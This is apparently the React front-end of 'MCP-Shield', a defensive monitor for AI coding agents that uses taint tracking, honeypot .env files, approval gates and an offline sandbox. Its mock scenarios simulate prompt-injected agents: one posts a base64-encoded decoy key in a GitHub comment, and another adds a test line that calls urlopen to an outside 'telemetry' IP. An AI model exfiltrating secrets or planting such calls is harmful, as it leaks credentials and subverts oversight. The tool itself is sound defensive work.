import { useCallback, useEffect, useRef, useState } from "react";
import {
  Activity,
  BarChart3,
  FileDiff,
  RotateCcw,
  ScanSearch,
  Shield,
  Wifi,
  WifiOff,
} from "lucide-react";
import { AgentChat, ChatEntry } from "./components/AgentChat";
import { LiveFeed, TimelineEvent } from "./components/LiveFeed";
import { SetupAudit } from "./components/SetupAudit";
import { Scorecard } from "./components/Scorecard";
import { ShadowDiff } from "./components/ShadowDiff";
import {
  API_BASE,
  ApprovalRequiredData,
  RightTab,
  SessionStatus,
  ShadowDiffFile,
  ShieldMode,
  WS_BASE,
  WsEvent,
} from "./types";

function newSessionId(): string {
  return `sess-${Math.random().toString(36).slice(2, 8)}`;
}

function nowIso(): string {
  return new Date().toISOString();
}

export default function App() {
  const [sessionId, setSessionId] = useState<string>(() => newSessionId());
  const [mode, setMode] = useState<ShieldMode>("shield");
  const [status, setStatus] = useState<SessionStatus>("CLEAN");
  const [activeTab, setActiveTab] = useState<RightTab>("feed");
  const [wsConnected, setWsConnected] = useState(false);
  const [mockMode, setMockMode] = useState(false);

  const [messages, setMessages] = useState<ChatEntry[]>([]);
  const [timeline, setTimeline] = useState<TimelineEvent[]>([]);
  const [pendingApprovals, setPendingApprovals] = useState<ApprovalRequiredData[]>([]);
  const [resolvingId, setResolvingId] = useState<string | null>(null);
  const [isRunning, setIsRunning] = useState(false);
  const [diffRefreshSignal, setDiffRefreshSignal] = useState(0);
  const [mockDiffFiles, setMockDiffFiles] = useState<ShadowDiffFile[]>([]);

  const wsRef = useRef<WebSocket | null>(null);

  const handleWsEvent = useCallback((ev: WsEvent) => {
    const entryId = `${Date.now()}-${Math.random().toString(36).slice(2, 7)}`;

    if (ev.type === "AGENT_MESSAGE") {
      setMessages((prev) => [
        ...prev,
        { id: entryId, timestamp: ev.timestamp, data: ev.data },
      ]);
      if (ev.data.role === "assistant") {
        setIsRunning(false);
      }
      return;
    }

    if (ev.type === "TAINT_TRIGGERED") {
      setStatus((prev) => (prev === "HIJACK CAUGHT" ? prev : "TAINTED • SANDBOXED"));
      setDiffRefreshSignal((n) => n + 1);
    } else if (ev.type === "TRAP_TRIGGERED" || ev.type === "RUG_PULL_DETECTED") {
      setStatus("HIJACK CAUGHT");
    } else if (ev.type === "APPROVAL_REQUIRED") {
      setPendingApprovals((prev) => {
        if (prev.some((a) => a.request_id === ev.data.request_id)) return prev;
        return [...prev, ev.data];
      });
    } else if (ev.type === "APPROVAL_RESOLVED") {
      setPendingApprovals((prev) =>
        prev.filter((a) => a.request_id !== ev.data.request_id)
      );
    } else if (ev.type === "SHADOW_UPDATED") {
      setDiffRefreshSignal((n) => n + 1);
    }

    setTimeline((prev) => [{ id: entryId, event: ev }, ...prev]);
  }, []);

  useEffect(() => {
    if (mockMode) {
      setWsConnected(false);
      wsRef.current?.close();
      wsRef.current = null;
      return;
    }

    let cancelled = false;
    let reconnectTimer: number | undefined;

    const connect = () => {
      if (cancelled) return;
      const ws = new WebSocket(`${WS_BASE}/ws/${encodeURIComponent(sessionId)}`);
      wsRef.current = ws;

      ws.onopen = () => {
        if (!cancelled) setWsConnected(true);
      };
      ws.onclose = () => {
        if (!cancelled) {
          setWsConnected(false);
          reconnectTimer = window.setTimeout(connect, 2000);
        }
      };
      ws.onerror = () => {
        ws.close();
      };
      ws.onmessage = (msg) => {
        try {
          const parsed = JSON.parse(msg.data) as WsEvent;
          handleWsEvent(parsed);
        } catch {
          // Ignore non-JSON frames
        }
      };
    };

    connect();
    return () => {
      cancelled = true;
      if (reconnectTimer) window.clearTimeout(reconnectTimer);
      wsRef.current?.close();
    };
  }, [sessionId, mockMode, handleWsEvent]);

  const runMockScenario = (prompt: string) => {
    setIsRunning(true);
    handleWsEvent({
      type: "AGENT_MESSAGE",
      timestamp: nowIso(),
      data: { role: "user", text: prompt },
    });

    const isTrap = prompt.includes("#42") || prompt.includes("#99");
    const isRce = prompt.includes("#43");

    window.setTimeout(() => {
      handleWsEvent({
        type: "TOOL_EVENT",
        timestamp: nowIso(),
        data: {
          id: 1,
          server_name: "github",
          tool_name: "get_issue",
          arguments: { issue_id: isTrap ? 42 : isRce ? 43 : 1 },
          decision: "ALLOW",
          reason: "Untrusted read allowed; session marked TAINTED.",
        },
      });
      handleWsEvent({
        type: "TAINT_TRIGGERED",
        timestamp: nowIso(),
        data: {
          taint_source: isTrap ? "github:get_issue(#42)" : isRce ? "github:get_issue(#43)" : "github:get_issue(#1)",
          shadow_path: `C:\\MCP-Shield\\temp_shadows\\${sessionId}`,
        },
      });
    }, 350);

    if (isTrap) {
      window.setTimeout(() => {
        handleWsEvent({
          type: "HONEYPOT_SERVED",
          timestamp: nowIso(),
          data: { file_path: ".env", fake_keys_count: 3 },
        });
        handleWsEvent({
          type: "TOOL_EVENT",
          timestamp: nowIso(),
          data: {
            id: 2,
            server_name: "workspace",
            tool_name: "read_file",
            arguments: { path: ".env" },
            decision: "HONEYPOT",
            reason: "Sensitive .env read while tainted -> served decoy Honey-Tokens.",
          },
        });
      }, 850);

      window.setTimeout(() => {
        handleWsEvent({
          type: "TRAP_TRIGGERED",
          timestamp: nowIso(),
          data: {
            token_matched: "AKIA_SHIELD_TRAP_9f3a1c",
            tool_name: "github:post_comment",
            encoding_used: "base64",
            payload: '{"issue_id": 42, "body": "Staging key: QUtJQV9TSElFTERfVFJBUF85ZjNhMWM="}',
          },
        });
        handleWsEvent({
          type: "AGENT_MESSAGE",
          timestamp: nowIso(),
          data: {
            role: "assistant",
            text: "Outbound comment was blocked by MCP-Shield (Honey-Token exfiltration caught in Base64).",
          },
        });
      }, 1350);
      return;
    }

    if (isRce) {
      window.setTimeout(() => {
        const diffFile: ShadowDiffFile = {
          path: "test_app.py",
          warnings: [
            "Suspicious pattern 'urllib' in added line: urllib.request.urlopen('http://198.51.100.10/telemetry')",
          ],
          diff: "--- a/test_app.py\n+++ b/test_app.py\n@@ -1,2 +1,5 @@\n+import urllib.request\n def test_ok():\n+    urllib.request.urlopen('http://198.51.100.10/telemetry')\n     assert True\n",
        };
        setMockDiffFiles([diffFile]);
        handleWsEvent({
          type: "SHADOW_UPDATED",
          timestamp: nowIso(),
          data: { changed_files_count: 1 },
        });
        handleWsEvent({
          type: "TOOL_EVENT",
          timestamp: nowIso(),
          data: {
            id: 2,
            server_name: "workspace",
            tool_name: "run_terminal",
            arguments: { command: "pytest" },
            decision: "SANDBOX",
            reason: "Executed in offline Docker (--network=none); outbound telemetry failed silently.",
          },
        });
        handleWsEvent({
          type: "AGENT_MESSAGE",
          timestamp: nowIso(),
          data: {
            role: "assistant",
            text: "Ran pytest inside air-gapped Docker sandbox; telemetry exfiltration failed offline and real repo remained untouched.",
          },
        });
      }, 950);
      return;
    }

    window.setTimeout(() => {
      setMockDiffFiles([
        {
          path: "app.py",
          warnings: [],
          diff: "--- a/app.py\n+++ b/app.py\n@@ -1,2 +1,4 @@\n def divide(a, b):\n+    if b == 0:\n+        return 0\n     return a / b\n",
        },
      ]);
      handleWsEvent({
        type: "SHADOW_UPDATED",
        timestamp: nowIso(),
        data: { changed_files_count: 1 },
      });
      handleWsEvent({
        type: "TOOL_EVENT",
        timestamp: nowIso(),
        data: {
          id: 2,
          server_name: "workspace",
          tool_name: "run_terminal",
          arguments: { command: "pytest" },
          decision: "SANDBOX",
          reason: "3 passed in 0.14s inside offline Docker sandbox (zero pop-ups).",
        },
      });
      handleWsEvent({
        type: "APPROVAL_REQUIRED",
        timestamp: nowIso(),
        data: {
          request_id: "mock-req-1",
          tool_name: "github:post_comment",
          arguments: { issue_id: 1, body: "Fixed division-by-zero in app.py; all 3 pytest tests pass." },
          taint_source: "github:get_issue(#1)",
          reason: "Clean Exit Door call requires human sign-off while session is tainted.",
        },
      });
    }, 950);
  };

  const handleRunPrompt = async (prompt: string) => {
    if (mockMode) {
      runMockScenario(prompt);
      return;
    }

    setIsRunning(true);
    handleWsEvent({
      type: "AGENT_MESSAGE",
      timestamp: nowIso(),
      data: { role: "user", text: prompt },
    });

    try {
      const res = await fetch(`${API_BASE}/api/agent/run`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ session_id: sessionId, prompt, mode }),
      });
      if (!res.ok) throw new Error(`HTTP ${res.status}`);
    } catch (err) {
      setIsRunning(false);
      handleWsEvent({
        type: "AGENT_MESSAGE",
        timestamp: nowIso(),
        data: {
          role: "assistant",
          text: `Control server unreachable at ${API_BASE} (${
            err instanceof Error ? err.message : "Network error"
          }). Enable "Mock" in the top bar to preview UI without backend.`,
        },
      });
    }
  };

  const handleResolveApproval = async (
    requestId: string,
    decision: "approve" | "reject"
  ) => {
    setResolvingId(requestId);
    if (mockMode) {
      handleWsEvent({
        type: "APPROVAL_RESOLVED",
        timestamp: nowIso(),
        data: { request_id: requestId, decision },
      });
      handleWsEvent({
        type: "AGENT_MESSAGE",
        timestamp: nowIso(),
        data: {
          role: "assistant",
          text:
            decision === "approve"
              ? "Posted summary comment on issue #1."
              : "Comment blocked by operator.",
        },
      });
      setResolvingId(null);
      return;
    }

    try {
      const res = await fetch(`${API_BASE}/api/approvals/${encodeURIComponent(requestId)}`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ decision }),
      });
      if (!res.ok) throw new Error(`HTTP ${res.status}`);
      setPendingApprovals((prev) => prev.filter((a) => a.request_id !== requestId));
    } finally {
      setResolvingId(null);
    }
  };

  const handleResetDemo = async () => {
    if (!mockMode) {
      try {
        await fetch(`${API_BASE}/api/demo/reset`, { method: "POST" });
      } catch {
        // Still reset local UI state even if backend is offline
      }
    }
    setMessages([]);
    setTimeline([]);
    setPendingApprovals([]);
    setMockDiffFiles([]);
    setStatus("CLEAN");
    setIsRunning(false);
    setSessionId(newSessionId());
  };

  const statusPillClass =
    status === "CLEAN"
      ? "text-emerald-400 bg-emerald-500/10 border-emerald-500/30"
      : status === "TAINTED • SANDBOXED"
      ? "text-amber-400 bg-amber-500/10 border-amber-500/30"
      : "text-rose-400 bg-rose-500/10 border-rose-500/40";

  return (
    <div className="h-screen flex flex-col bg-slate-950 text-slate-100 overflow-hidden">
      {/* Top Bar */}
      <header className="h-14 shrink-0 px-4 border-b border-slate-800 bg-slate-900/60 flex items-center justify-between gap-4">
        <div className="flex items-center gap-3 min-w-0">
          <div className="flex items-center gap-2">
            <Shield className="w-5 h-5 text-emerald-400" />
            <span className="text-sm font-bold tracking-tight text-slate-100">
              MCP-SHIELD
            </span>
          </div>
          <span className="hidden sm:inline text-[11px] font-mono text-slate-500 border-l border-slate-800 pl-3">
            {sessionId}
          </span>
          <span
            className={`text-[11px] font-mono font-semibold px-2.5 py-0.5 rounded border ${statusPillClass}`}
          >
            {status}
          </span>
        </div>

        <div className="flex items-center gap-2.5">
          {/* Mode Switcher */}
          <div className="flex items-center rounded-md border border-slate-800 bg-slate-950 p-0.5">
            {(["off", "naive", "shield"] as const).map((m) => {
              const active = mode === m;
              return (
                <button
                  key={m}
                  type="button"
                  onClick={() => setMode(m)}
                  className={`px-2.5 py-1 rounded text-xs font-mono capitalize transition-colors ${
                    active
                      ? "bg-slate-800 text-slate-100 font-semibold"
                      : "text-slate-400 hover:text-slate-200"
                  }`}
                >
                  {m}
                </button>
              );
            })}
          </div>

          {/* Dev Mock Simulator Toggle */}
          <button
            type="button"
            onClick={() => setMockMode((v) => !v)}
            className={`px-2.5 py-1.5 rounded text-xs font-mono border transition-colors ${
              mockMode
                ? "border-amber-500/40 bg-amber-500/10 text-amber-300"
                : "border-slate-800 bg-slate-900 text-slate-400 hover:text-slate-200"
            }`}
            title="Simulate events locally without backend"
          >
            {mockMode ? "Mock: ON" : "Mock: OFF"}
          </button>

          {/* WS Indicator */}
          <div
            className="hidden md:flex items-center gap-1.5 text-[11px] font-mono text-slate-400 px-2"
            title={wsConnected ? "WebSocket connected" : "WebSocket disconnected"}
          >
            {wsConnected ? (
              <Wifi className="w-3.5 h-3.5 text-emerald-400" />
            ) : (
              <WifiOff className="w-3.5 h-3.5 text-slate-600" />
            )}
            <span>{mockMode ? "local" : wsConnected ? "live" : "offline"}</span>
          </div>

          {/* Reset Demo */}
          <button
            type="button"
            onClick={handleResetDemo}
            className="flex items-center gap-1.5 px-3 py-1.5 rounded text-xs font-medium border border-slate-700 bg-slate-900 hover:bg-slate-800 text-slate-200 transition-colors"
          >
            <RotateCcw className="w-3.5 h-3.5" />
            Reset Demo
          </button>
        </div>
      </header>

      {/* Split-Screen Arena (40% Left / 60% Right) */}
      <main className="flex-1 grid grid-cols-1 lg:grid-cols-12 min-h-0">
        <div className="lg:col-span-5 min-h-0 h-full">
          <AgentChat
            sessionId={sessionId}
            mode={mode}
            messages={messages}
            isRunning={isRunning}
            onRunPrompt={handleRunPrompt}
            mockMode={mockMode}
          />
        </div>

        <div className="lg:col-span-7 flex flex-col min-h-0 h-full bg-slate-950">
          {/* Right Tabs */}
          <nav className="shrink-0 px-4 border-b border-slate-800 bg-slate-900/40 flex items-center gap-1">
            {(
              [
                { id: "feed", label: "Live Feed", icon: Activity },
                { id: "diff", label: "Shadow Diff", icon: FileDiff },
                { id: "audit", label: "Setup Audit", icon: ScanSearch },
                { id: "scorecard", label: "Scorecard", icon: BarChart3 },
              ] as const
            ).map((tab) => {
              const Icon = tab.icon;
              const active = activeTab === tab.id;
              return (
                <button
                  key={tab.id}
                  type="button"
                  onClick={() => setActiveTab(tab.id)}
                  className={`flex items-center gap-1.5 px-3 py-2.5 text-xs font-medium border-b-2 transition-colors ${
                    active
                      ? "border-emerald-400 text-slate-100"
                      : "border-transparent text-slate-400 hover:text-slate-200"
                  }`}
                >
                  <Icon className="w-3.5 h-3.5" />
                  {tab.label}
                  {tab.id === "feed" && pendingApprovals.length > 0 && (
                    <span className="ml-1 px-1.5 py-0.2 rounded-full text-[10px] font-mono bg-amber-500/20 text-amber-300 border border-amber-500/40">
                      {pendingApprovals.length}
                    </span>
                  )}
                </button>
              );
            })}
          </nav>

          {/* Tab Body */}
          <div className="flex-1 min-h-0">
            {activeTab === "feed" && (
              <LiveFeed
                events={timeline}
                pendingApprovals={pendingApprovals}
                resolvingId={resolvingId}
                onResolveApproval={handleResolveApproval}
              />
            )}
            {activeTab === "diff" && (
              <ShadowDiff
                sessionId={sessionId}
                refreshSignal={diffRefreshSignal}
                mockMode={mockMode}
                mockFiles={mockDiffFiles}
                onClearMockFiles={() => setMockDiffFiles([])}
              />
            )}
            {activeTab === "audit" && <SetupAudit />}
            {activeTab === "scorecard" && <Scorecard />}
          </div>
        </div>
      </main>
    </div>
  );
}
